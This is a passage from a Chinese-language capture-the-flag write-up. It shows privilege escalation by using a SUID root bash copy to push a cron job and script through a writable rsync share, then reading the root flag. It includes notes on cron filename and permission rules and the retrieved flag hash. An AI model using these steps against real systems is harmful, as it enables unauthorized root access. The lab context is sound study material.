  | /tmp/rootbash -p -c 'cat > /tmp/priv; chown root:root /tmp/priv; chmod 644 /tmp/priv'

cat <<'EOF' | /tmp/rootbash -p -c 'cat > /tmp/priv.sh; chown root:root /tmp/priv.sh; chmod 644 /tmp/priv.sh'
#!/bin/bash
cat /mnt2/root/root.txt > /tmp/rootflag.txt 2>/tmp/cat2err.txt
chmod 644 /tmp/rootflag.txt /tmp/cat2err.txt
ls -la /mnt2/root > /tmp/lsroot2.txt 2>&1
chmod 644 /tmp/lsroot2.txt
cat /mnt2/home/somaro/user.txt > /tmp/userflag2.txt 2>/dev/null
chmod 644 /tmp/userflag2.txt 2>/dev/null
EOF

cd /tmp
/tmp/rootbash -p -c 'rsync -a ./priv rsync://backup:873/src/etc/cron.d/ && rsync -a ./priv.sh rsync://backup:873/src/tmp/'
```

注意几个细节
1. **cron.d 文件名不要带 `.sh`/`.conf` 这种点号**，Debian 的 cron 按 `run-parts` 规则会忽略带点的文件名，所以定时任务文件叫 `priv`，脚本叫 `priv.sh`；
2. 文件属主必须是 `root:root`，权限 `644`，否则 cron 不执行；
3. 之前直接在 www-data shell 里 `cat > /tmp/priv` 会报 `Permission denied`，就是因为之前已经以 root 创建过 `/tmp/priv`，文件是 `root:root 644`，www-data 不能覆盖，不是 /tmp 不可写。遇到这种情况用 `/tmp/rootbash -p` 写或者先删除。

上传后确认一下
```
$ rsync rsync://backup:873/src/etc/cron.d/
drwxr-xr-x  ./
-rw-r--r--  .placeholder
-rw-r--r--  clean
-rw-r--r--  priv

$ rsync rsync://backup:873/src/tmp/
-rw-r--r--  priv.sh
```

## 5.2 等 cron 执行并取回 root.txt

`priv` 是每分钟执行一次，等 1 分钟左右再看 backup 的 `/tmp`：

```
$ rsync rsync://backup:873/src/tmp/
-rw-r--r--  priv.sh
-rw-r--r--  33  rootflag.txt
```
然后把 `rootflag.txt` 拉回 www：
```
$ rsync -a rsync://backup:873/src/tmp/rootflag.txt /tmp/rootflag.txt
$ cat /tmp/rootflag.txt
222b3df384b27ab07f55b19c6e0bf425
```

![](asert/Pasted%20image%2020261219180654.png)

![](asert/Pasted%20image%2020261219180819.png)